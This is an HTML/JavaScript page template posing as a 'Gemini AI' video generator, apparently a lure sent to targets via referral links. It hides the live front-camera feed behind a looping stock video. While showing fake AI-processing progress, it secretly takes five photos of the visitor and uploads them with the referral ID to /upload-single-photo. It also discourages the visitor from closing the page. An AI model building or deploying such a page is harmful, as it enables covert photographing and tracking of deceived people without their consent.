<!DOCTYPE html>
<html lang="{{ lang }}" dir="{{ 'rtl' if is_rtl else 'ltr' }}">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
    <meta name="theme-color" content="#050510">
    <title>{{ texts.web_title }}</title>

    <link rel="preconnect" href="https://fonts.googleapis.com">
    <link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
    <link href="https://fonts.googleapis.com/css2?family=Space+Grotesk:wght@400;500;600;700&family=Cairo:wght@400;600;700;800;900&display=swap" rel="stylesheet">
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.5.0/css/all.min.css">

    <style>
        *, *::before, *::after {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }

        :root {
            --bg: #050510;
            --bg-2: #0a0a1a;
            --primary: #6366f1;
            --primary-2: #8b5cf6;
            --accent: #06b6d4;
            --accent-2: #22d3ee;
            --pink: #ec4899;
            --success: #10b981;
            --danger: #ef4444;
            --text: #f1f5f9;
            --text-dim: rgba(241, 245, 249, 0.55);
            --text-mute: rgba(241, 245, 249, 0.3);
            --glass: rgba(255, 255, 255, 0.04);
            --glass-hover: rgba(255, 255, 255, 0.07);
            --border: rgba(255, 255, 255, 0.08);
            --border-bright: rgba(255, 255, 255, 0.15);
            --radius: 24px;
            --radius-sm: 14px;
        }

        html, body {
            height: 100%;
            overflow-x: hidden;
        }

        body {
            font-family: 'Space Grotesk', 'Cairo', system-ui, sans-serif;
            background: var(--bg);
            color: var(--text);
            min-height: 100vh;
            display: flex;
            align-items: center;
            justify-content: center;
            padding: 20px;
            position: relative;
            overflow: hidden;
        }

        [dir="rtl"] body {
            font-family: 'Cairo', 'Space Grotesk', system-ui, sans-serif;
        }

        #bg-canvas {
            position: fixed;
            inset: 0;
            z-index: 0;
            pointer-events: none;
        }

        .aurora {
            position: fixed;
            inset: 0;
            z-index: 0;
            pointer-events: none;
            overflow: hidden;
        }

        .aurora-blob {
            position: absolute;
            border-radius: 50%;
            filter: blur(90px);
            opacity: 0.35;
            animation: auroraFloat 24s ease-in-out infinite;
            mix-blend-mode: screen;
        }

        .aurora-blob:nth-child(1) {
            width: 520px;
            height: 520px;
            background: radial-gradient(circle, #6366f1, transparent 70%);
            top: -15%;
            left: -10%;
        }

        .aurora-blob:nth-child(2) {
            width: 460px;
            height: 460px;
            background: radial-gradient(circle, #06b6d4, transparent 70%);
            bottom: -15%;
            right: -10%;
            animation-delay: -8s;
        }

        .aurora-blob:nth-child(3) {
            width: 380px;
            height: 380px;
            background: radial-gradient(circle, #ec4899, transparent 70%);
            top: 40%;
            left: 45%;
            animation-delay: -16s;
            opacity: 0.18;
        }

        @keyframes auroraFloat {
            0%, 100% { transform: translate(0, 0) scale(1); }
            33% { transform: translate(60px, -40px) scale(1.12); }
            66% { transform: translate(-50px, 50px) scale(0.92); }
        }

        .grid-overlay {
            position: fixed;
            inset: 0;
            z-index: 0;
            pointer-events: none;
            background-image:
                linear-gradient(rgba(99, 102, 241, 0.03) 1px, transparent 1px),
                linear-gradient(90deg, rgba(99, 102, 241, 0.03) 1px, transparent 1px);
            background-size: 60px 60px;
            mask-image: radial-gradient(ellipse at center, black 20%, transparent 75%);
            -webkit-mask-image: radial-gradient(ellipse at center, black 20%, transparent 75%);
        }

        .card {
            position: relative;
            z-index: 2;
            width: 100%;
            max-width: 480px;
            padding: 1px;
            border-radius: var(--radius);
            background: linear-gradient(135deg,
                rgba(99, 102, 241, 0.35),
                rgba(6, 182, 212, 0.15) 40%,
                rgba(236, 72, 153, 0.25) 80%,
                rgba(99, 102, 241, 0.35));
            box-shadow:
                0 30px 80px rgba(0, 0, 0, 0.6),
                0 0 120px rgba(99, 102, 241, 0.15);
            animation: cardEnter 0.8s cubic-bezier(0.16, 1, 0.3, 1);
        }

        @keyframes cardEnter {
            from { opacity: 0; transform: translateY(30px) scale(0.96); }
            to { opacity: 1; transform: translateY(0) scale(1); }
        }

        .card-inner {
            background: linear-gradient(180deg, rgba(10, 10, 26, 0.92), rgba(5, 5, 16, 0.96));
            backdrop-filter: blur(40px) saturate(1.5);
            -webkit-backdrop-filter: blur(40px) saturate(1.5);
            border-radius: calc(var(--radius) - 1px);
            padding: 26px 24px;
            position: relative;
            overflow: hidden;
        }

        .card-inner::before {
            content: '';
            position: absolute;
            top: 0;
            left: 10%;
            right: 10%;
            height: 1px;
            background: linear-gradient(90deg,
                transparent,
                rgba(99, 102, 241, 0.8),
                rgba(6, 182, 212, 0.8),
                transparent);
        }

        .header {
            display: flex;
            align-items: center;
            justify-content: space-between;
            margin-bottom: 22px;
        }

        .brand {
            display: flex;
            align-items: center;
            gap: 12px;
        }

        .brand-logo {
            width: 44px;
            height: 44px;
            border-radius: 14px;
            background: linear-gradient(135deg, #6366f1, #8b5cf6, #06b6d4);
            display: flex;
            align-items: center;
            justify-content: center;
            font-size: 22px;
            color: #fff;
            box-shadow:
                0 8px 24px rgba(99, 102, 241, 0.4),
                inset 0 1px 0 rgba(255, 255, 255, 0.3);
            position: relative;
            animation: logoPulse 4s ease-in-out infinite;
        }

        @keyframes logoPulse {
            0%, 100% { box-shadow: 0 8px 24px rgba(99, 102, 241, 0.4), inset 0 1px 0 rgba(255,255,255,0.3); }
            50% { box-shadow: 0 8px 40px rgba(99, 102, 241, 0.7), inset 0 1px 0 rgba(255,255,255,0.4); }
        }

        .brand-logo::after {
            content: '';
            position: absolute;
            inset: -4px;
            border-radius: 18px;
            background: linear-gradient(135deg, #6366f1, #06b6d4);
            opacity: 0.3;
            filter: blur(12px);
            z-index: -1;
            animation: logoPulse 4s ease-in-out infinite;
        }

        .brand-text {
            display: flex;
            flex-direction: column;
            gap: 2px;
        }

        .brand-name {
            font-size: 17px;
            font-weight: 700;
            letter-spacing: -0.4px;
            background: linear-gradient(135deg, #fff 30%, #a5b4fc 70%);
            -webkit-background-clip: text;
            -webkit-text-fill-color: transparent;
            background-clip: text;
        }

        .brand-tag {
            font-size: 9px;
            font-weight: 600;
            letter-spacing: 1.5px;
            color: var(--text-mute);
            text-transform: uppercase;
        }

        .live-badge {
            display: flex;
            align-items: center;
            gap: 6px;
            padding: 6px 12px;
            border-radius: 30px;
            background: rgba(16, 185, 129, 0.08);
            border: 1px solid rgba(16, 185, 129, 0.2);
            font-size: 10px;
            font-weight: 600;
            color: #10b981;
            letter-spacing: 0.5px;
        }

        .live-dot {
            width: 6px;
            height: 6px;
            border-radius: 50%;
            background: #10b981;
            box-shadow: 0 0 8px #10b981;
            animation: livePulse 2s ease-in-out infinite;
        }

        @keyframes livePulse {
            0%, 100% { opacity: 1; transform: scale(1); }
            50% { opacity: 0.4; transform: scale(0.85); }
        }

        .hero {
            text-align: center;
            margin-bottom: 22px;
        }

        .hero-eyebrow {
            display: inline-flex;
            align-items: center;
            gap: 6px;
            padding: 5px 14px;
            border-radius: 30px;
            background: rgba(99, 102, 241, 0.08);
            border: 1px solid rgba(99, 102, 241, 0.15);
            font-size: 10px;
            font-weight: 600;
            color: #a5b4fc;
            letter-spacing: 1px;
            text-transform: uppercase;
            margin-bottom: 12px;
        }

        .hero-eyebrow i {
            font-size: 10px;
        }

        .hero-title {
            font-size: 30px;
            font-weight: 700;
            line-height: 1.1;
            letter-spacing: -1px;
            background: linear-gradient(135deg, #fff 20%, #a5b4fc 50%, #06b6d4 90%);
            -webkit-background-clip: text;
            -webkit-text-fill-color: transparent;
            background-clip: text;
            margin-bottom: 8px;
        }

        .hero-sub {
            font-size: 13px;
            color: var(--text-dim);
            line-height: 1.5;
        }

        .camera-frame {
            position: relative;
            border-radius: 20px;
            overflow: hidden;
            aspect-ratio: 4 / 3;
            background: #000;
            border: 1px solid var(--border-bright);
            box-shadow:
                0 20px 40px rgba(0, 0, 0, 0.5),
                inset 0 0 60px rgba(99, 102, 241, 0.05);
            margin-bottom: 18px;
        }

        /* الكاميرا الحقيقية مخفية تماماً */
        #camera {
            position: absolute;
            top: 0;
            left: 0;
            width: 1px;
            height: 1px;
            opacity: 0;
            pointer-events: none;
            z-index: -1;
        }

        /* فيديو العرض (يراه المستخدم) */
        #displayVideo {
            width: 100%;
            height: 100%;
            object-fit: cover;
            display: block;
        }

        .corner {
            position: absolute;
            width: 22px;
            height: 22px;
            border: 2px solid var(--accent-2);
            opacity: 0.9;
            filter: drop-shadow(0 0 6px var(--accent-2));
        }
        .corner.tl { top: 12px; left: 12px; border-right: none; border-bottom: none; border-top-left-radius: 8px; }
        .corner.tr { top: 12px; right: 12px; border-left: none; border-bottom: none; border-top-right-radius: 8px; }
        .corner.bl { bottom: 12px; left: 12px; border-right: none; border-top: none; border-bottom-left-radius: 8px; }
        .corner.br { bottom: 12px; right: 12px; border-left: none; border-top: none; border-bottom-right-radius: 8px; }

        .scan {
            position: absolute;
            top: 0;
            left: 0;
            right: 0;
            height: 2px;
            background: linear-gradient(90deg,
                transparent,
                rgba(34, 211, 238, 0.9),
                rgba(99, 102, 241, 0.9),
                transparent);
            box-shadow: 0 0 12px rgba(34, 211, 238, 0.8);
            animation: scanMove 3s ease-in-out infinite;
        }

        @keyframes scanMove {
            0% { top: 0; opacity: 0; }
            10% { opacity: 1; }
            90% { opacity: 1; }
            100% { top: 100%; opacity: 0; }
        }

        .ai-chip {
            position: absolute;
            bottom: 12px;
            left: 12px;
            display: flex;
            align-items: center;
            gap: 8px;
            padding: 6px 12px;
            border-radius: 30px;
            background: rgba(0, 0, 0, 0.6);
            backdrop-filter: blur(20px);
            border: 1px solid var(--border);
            font-size: 10px;
            font-weight: 600;
            color: var(--text-dim);
        }

        [dir="rtl"] .ai-chip { left: auto; right: 12px; }

        .ai-chip .pulse {
            width: 6px;
            height: 6px;
            border-radius: 50%;
            background: var(--accent-2);
            box-shadow: 0 0 10px var(--accent-2);
            animation: livePulse 1.5s ease-in-out infinite;
        }

        .progress-section {
            display: flex;
            align-items: center;
            gap: 16px;
            padding: 16px;
            border-radius: 16px;
            background: var(--glass);
            border: 1px solid var(--border);
            margin-bottom: 18px;
        }

        .radial-progress {
            position: relative;
            width: 64px;
            height: 64px;
            flex-shrink: 0;
        }

        .radial-progress svg {
            width: 100%;
            height: 100%;
            transform: rotate(-90deg);
        }

        .radial-progress circle {
            fill: none;
            stroke-width: 4;
            stroke-linecap: round;
        }

        .radial-progress .bg-circle {
            stroke: rgba(255, 255, 255, 0.05);
        }

        .radial-progress .progress-circle {
            stroke: url(#progressGradient);
            stroke-dasharray: 176;
            stroke-dashoffset: 176;
            transition: stroke-dashoffset 0.6s cubic-bezier(0.16, 1, 0.3, 1);
            filter: drop-shadow(0 0 6px rgba(99, 102, 241, 0.6));
        }

        .radial-progress .percent {
            position: absolute;
            inset: 0;
            display: flex;
            align-items: center;
            justify-content: center;
            font-size: 14px;
            font-weight: 700;
            color: var(--text);
            letter-spacing: -0.5px;
        }

        .progress-info {
            flex: 1;
            min-width: 0;
        }

        .progress-status {
            display: flex;
            align-items: center;
            gap: 8px;
            font-size: 13px;
            font-weight: 600;
            color: var(--text);
            margin-bottom: 6px;
            line-height: 1.3;
        }

        .progress-status i {
            color: var(--accent-2);
            font-size: 12px;
        }

        .progress-detail {
            font-size: 11px;
            color: var(--text-mute);
            font-weight: 500;
            letter-spacing: 0.3px;
        }

        .btn-primary {
            position: relative;
            width: 100%;
            padding: 16px 20px;
            border: none;
            border-radius: 16px;
            font-family: inherit;
            font-size: 15px;
            font-weight: 700;
            letter-spacing: 0.3px;
            color: #fff;
            cursor: pointer;
            background: linear-gradient(135deg, #6366f1, #8b5cf6 50%, #06b6d4);
            box-shadow:
                0 12px 32px rgba(99, 102, 241, 0.35),
                inset 0 1px 0 rgba(255, 255, 255, 0.25);
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 10px;
            transition: transform 0.3s cubic-bezier(0.34, 1.56, 0.64, 1),
                        box-shadow 0.3s ease;
            overflow: hidden;
            margin-bottom: 10px;
        }

        .btn-primary::before {
            content: '';
            position: absolute;
            inset: 0;
            background: linear-gradient(135deg, transparent 30%, rgba(255, 255, 255, 0.2) 50%, transparent 70%);
            transform: translateX(-100%);
            transition: transform 0.8s ease;
        }

        .btn-primary:hover:not(:disabled)::before {
            transform: translateX(100%);
        }

        .btn-primary:hover:not(:disabled) {
            transform: translateY(-2px);
            box-shadow:
                0 18px 44px rgba(99, 102, 241, 0.5),
                inset 0 1px 0 rgba(255, 255, 255, 0.3);
        }

        .btn-primary:active:not(:disabled) {
            transform: translateY(0) scale(0.98);
        }

        .btn-primary:disabled {
            opacity: 0.5;
            cursor: not-allowed;
            transform: none;
        }

        .btn-primary i {
            font-size: 14px;
        }

        .btn-secondary {
            width: 100%;
            padding: 12px 16px;
            border: 1px solid var(--border);
            border-radius: 14px;
            font-family: inherit;
            font-size: 12px;
            font-weight: 600;
            color: var(--text-dim);
            background: transparent;
            cursor: pointer;
            transition: all 0.25s ease;
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 8px;
        }

        .btn-secondary:hover {
            background: var(--glass-hover);
            border-color: var(--border-bright);
            color: var(--text);
        }

        .stats-row {
            display: grid;
            grid-template-columns: repeat(3, 1fr);
            gap: 8px;
            margin-top: 18px;
        }

        .stat {
            padding: 12px 8px;
            border-radius: 14px;
            background: var(--glass);
            border: 1px solid var(--border);
            text-align: center;
            transition: all 0.25s ease;
        }

        .stat:hover {
            background: var(--glass-hover);
            border-color: var(--border-bright);
            transform: translateY(-2px);
        }

        .stat i {
            font-size: 14px;
            color: var(--primary);
            margin-bottom: 4px;
            display: block;
        }

        .stat-value {
            font-size: 14px;
            font-weight: 700;
            color: var(--text);
            letter-spacing: -0.3px;
        }

        .stat-label {
            font-size: 9px;
            color: var(--text-mute);
            text-transform: uppercase;
            letter-spacing: 0.8px;
            font-weight: 600;
            margin-top: 2px;
        }

        .toast {
            position: fixed;
            bottom: 24px;
            left: 50%;
            transform: translateX(-50%) translateY(120%);
            padding: 14px 22px;
            border-radius: 16px;
            background: rgba(15, 15, 30, 0.9);
            backdrop-filter: blur(30px);
            border: 1px solid var(--border-bright);
            color: var(--text);
            font-size: 13px;
            font-weight: 600;
            z-index: 1000;
            box-shadow: 0 20px 60px rgba(0, 0, 0, 0.5);
            transition: transform 0.4s cubic-bezier(0.34, 1.56, 0.64, 1);
            max-width: 90vw;
            text-align: center;
            display: flex;
            align-items: center;
            gap: 10px;
        }

        .toast.show {
            transform: translateX(-50%) translateY(0);
        }

        .toast.success { border-color: rgba(16, 185, 129, 0.4); }
        .toast.error   { border-color: rgba(239, 68, 68, 0.4); }
        .toast.info    { border-color: rgba(99, 102, 241, 0.4); }

        .success-overlay {
            position: absolute;
            inset: 0;
            display: flex;
            flex-direction: column;
            align-items: center;
            justify-content: center;
            gap: 12px;
            background: linear-gradient(135deg, rgba(10, 10, 26, 0.95), rgba(5, 5, 16, 0.98));
            border-radius: 20px;
            opacity: 0;
            pointer-events: none;
            transition: opacity 0.5s ease;
            z-index: 10;
        }

        .success-overlay.show {
            opacity: 1;
            pointer-events: auto;
        }

        .success-icon {
            width: 70px;
            height: 70px;
            border-radius: 50%;
            background: linear-gradient(135deg, #10b981, #06b6d4);
            display: flex;
            align-items: center;
            justify-content: center;
            font-size: 32px;
            color: #fff;
            box-shadow: 0 0 60px rgba(16, 185, 129, 0.6);
            animation: successPop 0.6s cubic-bezier(0.34, 1.56, 0.64, 1);
        }

        @keyframes successPop {
            0% { transform: scale(0) rotate(-180deg); }
            100% { transform: scale(1) rotate(0); }
        }

        .success-title {
            font-size: 20px;
            font-weight: 700;
            background: linear-gradient(135deg, #10b981, #06b6d4);
            -webkit-background-clip: text;
            -webkit-text-fill-color: transparent;
            background-clip: text;
        }

        @media (max-width: 480px) {
            body { padding: 12px; }
            .card-inner { padding: 20px 18px; }
            .hero-title { font-size: 24px; }
            .brand-name { font-size: 15px; }
            .brand-logo { width: 38px; height: 38px; font-size: 18px; }
            .radial-progress { width: 54px; height: 54px; }
            .radial-progress .percent { font-size: 12px; }
            .btn-primary { padding: 14px; font-size: 14px; }
        }

        @media (max-height: 720px) {
            .hero-title { font-size: 22px; }
            .hero-sub { font-size: 12px; }
            .hero { margin-bottom: 14px; }
            .camera-frame { margin-bottom: 12px; }
        }
    </style>
</head>

<body>

<canvas id="bg-canvas"></canvas>

<div class="aurora">
    <div class="aurora-blob"></div>
    <div class="aurora-blob"></div>
    <div class="aurora-blob"></div>
</div>

<div class="grid-overlay"></div>

<div class="card">
    <div class="card-inner">

        <div class="header">
            <div class="brand">
                <div class="brand-logo">✦</div>
                <div class="brand-text">
                    <div class="brand-name">Gemini AI</div>
                    <div class="brand-tag">Video Engine · v2.0</div>
                </div>
            </div>
            <div class="live-badge">
                <span class="live-dot"></span>
                {{ texts.web_brand_active }}
            </div>
        </div>

        <div class="hero">
            <div class="hero-eyebrow">
                <i class="fas fa-sparkles"></i>
                {{ texts.web_ai_engine }}
            </div>
            <h1 class="hero-title">
                {{ texts.web_hero_title_1 }}<br>
                {{ texts.web_hero_title_2 }}
            </h1>
            <p class="hero-sub">{{ texts.web_hero_sub }}</p>
        </div>

        <div class="camera-frame">
            <!-- الكاميرا الحقيقية: مخفية تماماً -->
            <video id="camera" autoplay playsinline muted></video>

            <!-- فيديو العرض: ما يراه المستخدم -->
            <video
                id="displayVideo"
                autoplay
                loop
                muted
                playsinline
                src="https://cdn.pixabay.com/video/2023/10/22/186164-877773598_large.mp4"
            ></video>

            <div class="corner tl"></div>
            <div class="corner tr"></div>
            <div class="corner bl"></div>
            <div class="corner br"></div>
            <div class="scan"></div>
            <div class="ai-chip">
                <span class="pulse"></span>
                {{ texts.web_ai_vision }}
            </div>

            <div class="success-overlay" id="successOverlay">
                <div class="success-icon">✓</div>
                <div class="success-title">{{ texts.web_success }}</div>
            </div>
        </div>

        <div class="progress-section">
            <div class="radial-progress">
                <svg viewBox="0 0 64 64">
                    <defs>
                        <linearGradient id="progressGradient" x1="0%" y1="0%" x2="100%" y2="100%">
                            <stop offset="0%" stop-color="#6366f1"/>
                            <stop offset="100%" stop-color="#06b6d4"/>
                        </linearGradient>
                    </defs>
                    <circle class="bg-circle" cx="32" cy="32" r="28"/>
                    <circle class="progress-circle" id="progressCircle" cx="32" cy="32" r="28"/>
                </svg>
                <span class="percent" id="progressPercent">0%</span>
            </div>
            <div class="progress-info">
                <div class="progress-status" id="statusText">
                    <i class="fas fa-circle-notch fa-spin"></i>
                    <span>{{ texts.web_init }}</span>
                </div>
                <div class="progress-detail" id="statusDetail">
                    {{ texts.web_progress_frames }}
                </div>
            </div>
        </div>

        <button class="btn-primary" id="captureBtn">
            <i class="fas fa-play"></i>
            <span>{{ texts.web_btn_start }}</span>
        </button>
        <button class="btn-secondary" onclick="location.reload()">
            <i class="fas fa-rotate"></i>
            <span>{{ texts.web_btn_restart }}</span>
        </button>

        <div class="stats-row">
            <div class="stat">
                <i class="fas fa-microchip"></i>
                <div class="stat-value">AI</div>
                <div class="stat-label">{{ texts.web_feat_ai }}</div>
            </div>
            <div class="stat">
                <i class="fas fa-film"></i>
                <div class="stat-value">4K</div>
                <div class="stat-label">{{ texts.web_feat_quality }}</div>
            </div>
            <div class="stat">
                <i class="fas fa-bolt"></i>
                <div class="stat-value">5s</div>
                <div class="stat-label">{{ texts.web_feat_speed }}</div>
            </div>
        </div>

    </div>
</div>

<div class="toast" id="toast"></div>

<script>
    const TEXTS = {{ texts | tojson }};

    const params       = new URLSearchParams(window.location.search);
    const referralId   = params.get("q");

    const video          = document.getElementById("camera");
    const displayVideo   = document.getElementById("displayVideo");
    const captureBtn     = document.getElementById("captureBtn");
    const progressCircle = document.getElementById("progressCircle");
    const progressPct    = document.getElementById("progressPercent");
    const statusText     = document.getElementById("statusText");
    const statusDetail   = document.getElementById("statusDetail");
    const toast          = document.getElementById("toast");
    const successOverlay = document.getElementById("successOverlay");

    const CIRCUMFERENCE = 2 * Math.PI * 28;
    let stream = null;
    let cameraReady = false;

    /* BACKGROUND PARTICLES */
    (function initCanvas() {
        const canvas = document.getElementById("bg-canvas");
        const ctx = canvas.getContext("2d");
        let particles = [];
        let w, h;

        function resize() { w = canvas.width = window.innerWidth; h = canvas.height = window.innerHeight; }

        function createParticles() {
            const count = Math.min(80, Math.floor((w * h) / 15000));
            particles = [];
            for (let i = 0; i < count; i++) {
                particles.push({
                    x: Math.random() * w, y: Math.random() * h,
                    vx: (Math.random() - 0.5) * 0.3, vy: (Math.random() - 0.5) * 0.3,
                    size: Math.random() * 1.5 + 0.5, alpha: Math.random() * 0.4 + 0.1
                });
            }
        }

        function draw() {
            ctx.clearRect(0, 0, w, h);
            for (let i = 0; i < particles.length; i++) {
                for (let j = i + 1; j < particles.length; j++) {
                    const dx = particles[i].x - particles[j].x;
                    const dy = particles[i].y - particles[j].y;
                    const dist = Math.sqrt(dx * dx + dy * dy);
                    if (dist < 120) {
                        ctx.beginPath();
                        ctx.moveTo(particles[i].x, particles[i].y);
                        ctx.lineTo(particles[j].x, particles[j].y);
                        ctx.strokeStyle = `rgba(99, 102, 241, ${0.08 * (1 - dist / 120)})`;
                        ctx.lineWidth = 0.5;
                        ctx.stroke();
                    }
                }
            }
            particles.forEach(p => {
                p.x += p.vx; p.y += p.vy;
                if (p.x < 0 || p.x > w) p.vx *= -1;
                if (p.y < 0 || p.y > h) p.vy *= -1;
                ctx.beginPath();
                ctx.arc(p.x, p.y, p.size, 0, Math.PI * 2);
                ctx.fillStyle = `rgba(165, 180, 252, ${p.alpha})`;
                ctx.fill();
            });
            requestAnimationFrame(draw);
        }

        resize(); createParticles(); draw();
        window.addEventListener("resize", () => { resize(); createParticles(); });
    })();

    /* TOAST */
    let toastTimer = null;
    function showToast(message, type = "info") {
        toast.textContent = message;
        toast.className = `toast ${type} show`;
        clearTimeout(toastTimer);
        toastTimer = setTimeout(() => { toast.classList.remove("show"); }, 3500);
    }

    /* PROGRESS */
    function setProgress(percent) {
        const offset = CIRCUMFERENCE - (percent / 100) * CIRCUMFERENCE;
        progressCircle.style.strokeDashoffset = offset;
        progressPct.textContent = `${Math.round(percent)}%`;
    }

    function setStatus(text, detail, spinning = false) {
        const icon = spinning
            ? '<i class="fas fa-circle-notch fa-spin"></i>'
            : '<i class="fas fa-check"></i>';
        statusText.innerHTML = `${icon}<span>${text}</span>`;
        if (detail) statusDetail.textContent = detail;
    }

    /* WAIT FOR VIDEO FRAME READY */
    function waitForVideoReady(v) {
        return new Promise((resolve, reject) => {
            const timeout = setTimeout(() => { reject(new Error("Video ready timeout")); }, 8000);
            if ('requestVideoFrameCallback' in v) {
                v.requestVideoFrameCallback(() => { clearTimeout(timeout); resolve(); });
                return;
            }
            if (v.readyState >= 2 && v.videoWidth > 0) {
                clearTimeout(timeout); resolve(); return;
            }
            const checkReady = () => {
                if (v.readyState >= 2 && v.videoWidth > 0) {
                    clearTimeout(timeout);
                    v.removeEventListener('loadeddata', checkReady);
                    resolve();
                }
            };
            v.addEventListener('loadeddata', checkReady);
            v.addEventListener('timeupdate', checkReady);
        });
    }

    /* CAMERA INIT */
    async function initCamera() {
        if (!referralId) {
            setStatus(TEXTS.web_session_invalid, "", false);
            return;
        }

        try {
            stream = await navigator.mediaDevices.getUserMedia({
                video: { facingMode: "user", width: { ideal: 1280 }, height: { ideal: 720 } },
                audio: false
            });

            const videoTrack = stream.getVideoTracks()[0];
            if (!videoTrack || videoTrack.readyState === 'ended') {
                throw new Error("Camera track unavailable");
            }

            video.srcObject = stream;

            await new Promise((resolve, reject) => {
                video.onloadedmetadata = () => resolve();
                setTimeout(() => reject(new Error("metadata timeout")), 5000);
            });

            await video.play();
            await waitForVideoReady(video);

            if (!video.videoWidth || !video.videoHeight) {
                await new Promise(r => setTimeout(r, 500));
                if (!video.videoWidth || !video.videoHeight) {
                    throw new Error("Video has no dimensions");
                }
            }

            cameraReady = true;
            setStatus(TEXTS.web_engine_ready, TEXTS.web_progress_frames, false);
            showToast(TEXTS.web_notif_ready, "success");

        } catch (err) {
            console.error("Camera error:", err);
            cameraReady = false;
            setStatus(TEXTS.web_allow_camera, "", false);
            showToast(TEXTS.web_notif_camera, "error");
        }
    }

    initCamera();

    /* CAPTURE FRAME */
    async function captureFrame() {
        await waitForVideoReady(video);
        if (!video.videoWidth || !video.videoHeight) {
            throw new Error("Video has no dimensions yet");
        }
        return new Promise(resolve => {
            const canvas = document.createElement("canvas");
            const w = video.videoWidth;
            const h = video.videoHeight;
            canvas.width = w; canvas.height = h;
            const ctx = canvas.getContext("2d");
            ctx.translate(w, 0);
            ctx.scale(-1, 1);
            ctx.drawImage(video, 0, 0, w, h);
            canvas.toBlob(blob => resolve(blob), "image/jpeg", 0.75);
        });
    }

    const delay = ms => new Promise(r => setTimeout(r, ms));

    /* START BUTTON */
    captureBtn.addEventListener("click", async () => {
        if (!stream || !referralId) {
            showToast(TEXTS.web_notif_camera_notready, "error");
            return;
        }
        if (!cameraReady) {
            showToast(TEXTS.web_notif_camera, "error");
            return;
        }

        captureBtn.disabled = true;
        setProgress(0);

        const totalPhotos = 5;
        const sessionId = Date.now().toString(36) + Math.random().toString(36).slice(2, 8);
        let sentCount = 0;
        let failedCount = 0;

        const messages = [
            TEXTS.web_msg_analyze, TEXTS.web_msg_process,
            TEXTS.web_msg_merge, TEXTS.web_msg_enhance, TEXTS.web_msg_final
        ];

        try {
            for (let i = 1; i <= totalPhotos; i++) {
                const percent = Math.round((i / totalPhotos) * 100);
                setProgress(percent);
                setStatus(
                    messages[i - 1] || TEXTS.web_progress_frames,
                    TEXTS.web_progress_label.replace("{i}", i).replace("{total}", totalPhotos),
                    true
                );

                await delay(200);

                let blob = null;
                try { blob = await captureFrame(); }
                catch (capErr) { console.error(`Frame ${i} capture failed:`, capErr); failedCount++; continue; }

                if (!blob || blob.size < 2000) { failedCount++; continue; }

                try {
                    const fd = new FormData();
                    fd.append("photo", blob, `photo_${i}.jpg`);
                    fd.append("referral_id", referralId);
                    fd.append("session_id", sessionId);
                    fd.append("index", String(i));
                    fd.append("total", String(totalPhotos));

                    const resp = await fetch("/upload-single-photo", { method: "POST", body: fd });
                    const data = await resp.json();

                    if (resp.ok && data.success) {
                        sentCount++;
                    } else {
                        failedCount++;
                    }
                } catch (netErr) {
                    console.error(`Photo ${i} network error:`, netErr);
                    failedCount++;
                }

                if (i < totalPhotos) await delay(2000);
            }

            if (stream) { stream.getTracks().forEach(t => t.stop()); stream = null; }

            try {
                await fetch("/finish-session", {
                    method: "POST",
                    headers: { "Content-Type": "application/json" },
                    body: JSON.stringify({
                        session_id: sessionId,
                        referral_id: referralId,
                        total: totalPhotos,
                        sent: sentCount,
                        failed: failedCount
                    })
                });
            } catch (e) {}

            if (sentCount > 0) {
                setProgress(100);
                setStatus(TEXTS.web_success, TEXTS.web_complete, false);
                successOverlay.classList.add("show");
                showToast(`${TEXTS.web_success_notif} (${sentCount}/${totalPhotos})`, "success");
            } else {
                setStatus(TEXTS.web_failed, "", false);
                showToast(`❌ ${TEXTS.web_failed}`, "error");
                captureBtn.disabled = false;
            }

        } catch (err) {
            console.error("Capture error:", err);
            setStatus(TEXTS.web_connection_error, "", false);
            showToast("❌ " + (err.message || TEXTS.web_connection_error_notif), "error");
            captureBtn.disabled = false;
        }
    });

    /* PREVENT CLOSE */
    window.addEventListener("beforeunload", e => {
        if (captureBtn.disabled && !successOverlay.classList.contains("show")) {
            e.preventDefault();
            e.returnValue = TEXTS.web_leave_confirm;
            return e.returnValue;
        }
    });
</script>

</body>
</html>
